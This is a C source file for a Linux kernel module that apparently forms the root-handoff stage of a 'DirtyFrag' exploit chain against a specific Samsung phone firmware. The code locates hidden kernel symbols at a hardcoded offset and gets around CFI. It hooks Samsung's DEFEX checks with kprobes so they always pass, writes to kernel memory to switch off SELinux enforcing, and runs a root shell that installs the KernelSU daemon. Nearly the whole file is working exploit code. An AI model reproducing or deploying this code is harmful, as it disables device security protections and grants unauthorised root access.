#include <linux/init.h>
#include <linux/kernel.h>
#include <linux/kmod.h>
#include <linux/kprobes.h>
#include <linux/module.h>
#include <linux/printk.h>
#include <linux/string.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("polygraphene");
MODULE_DESCRIPTION("DirtyFrag RMG Next handoff LKM");

/*
 * RMG Next passes the KernelSU manager package to insmod. Restrict it to package-name
 * characters before putting it into the shell command below.
 */
static char package_name[64] = "me.weishu.kernelsu";
module_param_string(package_name, package_name, sizeof(package_name), 0);

/* These paths must match UniversalRootRun.daemonPath() and the daemon's late-load. */
#define DAEMON_PATH "/data/user_de/0/dev.rushiranpise.rmgnext/ksud"
#define DAEMON_STAGE "/data/local/tmp/.ksud-stage"
#define DAEMON_LOG "/data/local/tmp/dfroot-ksud.log"
#define HANDOFF_STARTED "/data/local/tmp/dfroot-ksud-started"

extern int sprint_symbol(char *buffer, unsigned long address);

typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
typedef struct subprocess_info *(*usermodehelper_setup_t)(
	const char *path, char **argv, char **envp, gfp_t gfp_mask,
	int (*init)(struct subprocess_info *info, struct cred *new),
	void (*cleanup)(struct subprocess_info *info), void *data);
typedef int (*usermodehelper_exec_t)(struct subprocess_info *info, int wait);

static unsigned long (*kln_addr)(const char *name);

/* Exact SLIZH2 kernel.Image spacing, checked at runtime with sprint_symbol(). */
#define KALLSYMS_LOOKUP_FROM_SPRINT_SYMBOL	0xaa4UL

#ifdef CONFIG_SEC_R9Q_PROJECT
#if !defined(CONFIG_MACH_R9Q_EUR_OPENX) || !defined(CONFIG_SECURITY_SELINUX_DEVELOP)
#error Target SELinux layout has not been verified
#endif
/* Verified for SM-G990BXXSLIZH2: selinux_state.enforcing is at byte offset 1. */
#define SELINUX_ENFORCING_OFFSET 1
#else
#define SELINUX_ENFORCING_OFFSET 0
#endif

static int name_is(const char *buf, const char *want)
{
	int i;

	for (i = 0; want[i]; i++) {
		if (buf[i] != want[i])
			return 0;
	}
	/* Exact function start: name must be followed by "+0x0/". */
	return buf[i] == '+' && buf[i + 1] == '0' && buf[i + 2] == 'x' &&
	       buf[i + 3] == '0' && buf[i + 4] == '/';
}

static unsigned long get_sprint_symbol_address(void)
{
	unsigned long address;

	asm volatile("adrp %0, sprint_symbol; add %0, %0, :lo12:sprint_symbol"
		     : "=&r"(address));
	return address;
}

/*
 * With Clang CFI, the kernel's exported function address can name a four-byte
 * CFI jump-table entry rather than the function body. Follow only an AArch64
 * unconditional branch and verify its destination with sprint_symbol().
 */
static unsigned long sprint_symbol_body_address(void)
{
	char symbol[256];
	unsigned long entry = get_sprint_symbol_address();
	unsigned long target;
	u32 instruction;
	s64 imm26;

	memset(symbol, 0, sizeof(symbol));
	sprint_symbol(symbol, entry);
	if (name_is(symbol, "sprint_symbol"))
		return entry;
	if (!name_is(symbol, "sprint_symbol.cfi_jt")) {
		pr_err("dirtyfrag: sprint_symbol anchor check failed (%s)\n", symbol);
		return 0;
	}

	instruction = READ_ONCE(*(u32 *)entry);
	if ((instruction & 0xfc000000U) != 0x14000000U) {
		pr_err("dirtyfrag: unexpected sprint_symbol CFI thunk instruction %08x\n",
		       instruction);
		return 0;
	}

	imm26 = instruction & 0x03ffffffU;
	if (imm26 & (1LL << 25))
		imm26 -= 1LL << 26;
	target = entry + (unsigned long)(imm26 * 4);

	memset(symbol, 0, sizeof(symbol));
	sprint_symbol(symbol, target);
	if (!name_is(symbol, "sprint_symbol")) {
		pr_err("dirtyfrag: sprint_symbol CFI target check failed (%s)\n",
		       symbol);
		return 0;
	}

	pr_info("dirtyfrag: resolved sprint_symbol CFI jump table %px -> %px\n",
		(void *)entry, (void *)target);
	return target;
}

static unsigned long find_kallsyms_lookup_name(unsigned long sprint_address)
{
	static char symbol[256];
	unsigned long address;

	if (sprint_address < KALLSYMS_LOOKUP_FROM_SPRINT_SYMBOL) {
		pr_err("dirtyfrag: sprint_symbol address underflows target offset\n");
		return 0;
	}

	address = sprint_address - KALLSYMS_LOOKUP_FROM_SPRINT_SYMBOL;
	memset(symbol, 0, sizeof(symbol));
	sprint_symbol(symbol, address);
	if (!name_is(symbol, "kallsyms_lookup_name")) {
		pr_err("dirtyfrag: SLIZH2 kallsyms candidate check failed at %px (%s)\n",
		       (void *)address, symbol);
		return 0;
	}

	pr_info("dirtyfrag: validated kallsyms_lookup_name at %px (sprint_symbol - 0x%lx)\n",
		(void *)address, KALLSYMS_LOOKUP_FROM_SPRINT_SYMBOL);
	return address;
}

static int package_name_is_safe(void)
{
	int i;

	for (i = 0; package_name[i]; i++) {
		char c = package_name[i];

		if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
		      (c >= '0' && c <= '9') || c == '.' || c == '_'))
			return 0;
	}
	return i > 0 && i < sizeof(package_name);
}

/* Samsung DEFEX blocks parts of the usermode-helper exec path on this device family. */
static int defex_pre_handler(struct kprobe *probe, struct pt_regs *regs)
{
	(void)probe;
	regs->regs[0] = 0;
	regs->pc = regs->regs[30];
	return 1;
}

static struct kprobe kp_user_exec = {
	.symbol_name = "task_defex_user_exec",
	.pre_handler = defex_pre_handler,
};
static struct kprobe kp_dc_path = {
	.symbol_name = "get_dc_target_dpath",
	.pre_handler = defex_pre_handler,
};

static int __init __attribute__((no_sanitize("cfi"))) dirtyfrag_init(void)
{
	char command[1024];
	char *argv[] = { "/system/bin/sh", "-c", command, NULL };
	static char *envp[] = {
		"HOME=/",
		"PATH=/sbin:/vendor/bin:/system/bin:/system/xbin",
		NULL,
	};
	unsigned long anchor;
	unsigned long found = 0;
	unsigned long selinux_state;
	unsigned long setup_addr;
	unsigned long exec_addr;
	usermodehelper_setup_t umh_setup;
	usermodehelper_exec_t umh_exec;
	struct subprocess_info *info;
	int probe_user_exec;
	int probe_dc_path;
	int ret;

	/* Resolve and validate the exported symbol's CFI jump-table entry if present. */
	anchor = sprint_symbol_body_address();
	if (!anchor)
		return -ENODEV;

	/* Resolve the exact SLIZH2 offset and fail closed if the name disagrees. */
	found = find_kallsyms_lookup_name(anchor);
	if (!found) {
		return -ENODEV;
	}
	kln_addr = (kallsyms_lookup_name_t)found;

	selinux_state = kln_addr("selinux_state");
	if (!selinux_state) {
		pr_err("dirtyfrag: selinux_state unresolved\n");
		return -ENODEV;
	}
	pr_info("dirtyfrag: selinux_state resolved at %px\n", (void *)selinux_state);

	if (!package_name_is_safe()) {
		pr_err("dirtyfrag: invalid package_name module parameter\n");
		return -EINVAL;
	}

	setup_addr = kln_addr("call_usermodehelper_setup");
	exec_addr = kln_addr("call_usermodehelper_exec");
	if (!setup_addr || !exec_addr) {
		pr_err("dirtyfrag: usermode-helper symbols missing (setup=%px exec=%px)\n",
		       (void *)setup_addr, (void *)exec_addr);
		return -ENOENT;
	}
	pr_info("dirtyfrag: usermode-helper symbols resolved\n");
	umh_setup = (usermodehelper_setup_t)setup_addr;
	umh_exec = (usermodehelper_exec_t)exec_addr;
	probe_user_exec = register_kprobe(&kp_user_exec);
	probe_dc_path = register_kprobe(&kp_dc_path);
	if (probe_user_exec)
		pr_warn("dirtyfrag: DEFEX exec probe registration failed: %d\n", probe_user_exec);
	if (probe_dc_path)
		pr_warn("dirtyfrag: DEFEX path probe registration failed: %d\n", probe_dc_path);

	/*
	 * Record entry into the root helper before touching the daemon. The native
	 * loader's 5-second timeout otherwise looks identical when module init never
	 * starts and when late-load is still running. Keep the daemon available if
	 * late-load fails before consuming its stage copy.
	 */
	ret = snprintf(command, sizeof(command),
		       "exec >> %s 2>&1; "
		       "/system/bin/rm -f %s; "
		       "echo 'dirtyfrag: handoff shell started'; "
		       "/system/bin/touch %s || { echo 'dirtyfrag: cannot create start marker'; /system/bin/touch /dev/dfm1; exit 10; }; "
		       "echo 'DEFEX probe results: exec=%d path=%d'; "
		       "/system/bin/cp %s %s || { echo 'dirtyfrag: daemon copy failed'; /system/bin/touch /dev/dfm1; exit 11; }; "
		       "/system/bin/chmod 0755 %s || { echo 'dirtyfrag: chmod failed'; /system/bin/touch /dev/dfm1; exit 12; }; "
		       "echo 'dirtyfrag: invoking ksud late-load'; "
		       "%s late-load --package-name %s; "
		       "status=$?; echo \"dirtyfrag: late-load exited with status $status\"; "
		       "if [ \"$status\" -eq 0 ]; then /system/bin/touch /dev/dfm0; "
		       "else /system/bin/touch /dev/dfm1; fi; "
		       "exit \"$status\"",
		       DAEMON_LOG, HANDOFF_STARTED, HANDOFF_STARTED,
		       probe_user_exec, probe_dc_path,
		       DAEMON_PATH, DAEMON_STAGE, DAEMON_STAGE,
		       DAEMON_PATH, package_name);
	if (ret < 0 || ret >= sizeof(command)) {
		pr_err("dirtyfrag: late-load command did not fit\n");
		if (kp_user_exec.addr)
			unregister_kprobe(&kp_user_exec);
		if (kp_dc_path.addr)
			unregister_kprobe(&kp_dc_path);
		return -E2BIG;
	}

	info = umh_setup("/system/bin/sh", argv, envp, GFP_KERNEL, NULL, NULL, NULL);
	if (!info) {
		pr_err("dirtyfrag: usermodehelper_setup returned NULL\n");
		if (kp_user_exec.addr)
			unregister_kprobe(&kp_user_exec);
		if (kp_dc_path.addr)
			unregister_kprobe(&kp_dc_path);
		return -ENOMEM;
	}
	info->path = "/system/bin/sh";

	/* Change the target's SELinux state only after all handoff prerequisites are ready. */
	*(volatile unsigned char *)(selinux_state + SELINUX_ENFORCING_OFFSET) = 0;
	pr_info("dirtyfrag: SELinux enforcing cleared\n");

	pr_info("dirtyfrag: staging daemon and invoking late-load for %s\n", package_name);
	ret = umh_exec(info, UMH_WAIT_PROC);
	if (kp_user_exec.addr)
		unregister_kprobe(&kp_user_exec);
	if (kp_dc_path.addr)
		unregister_kprobe(&kp_dc_path);
	if (ret)
		pr_err("dirtyfrag: usermodehelper_exec failed: %d\n", ret);
	else
		pr_info("dirtyfrag: late-load command returned successfully\n");

	/* The module's init side effects are complete; the exploit expects this to unload it. */
	return -E2BIG;
}

/* No module_exit: successful execution returns an error so the temporary module unloads. */
module_init(dirtyfrag_init);
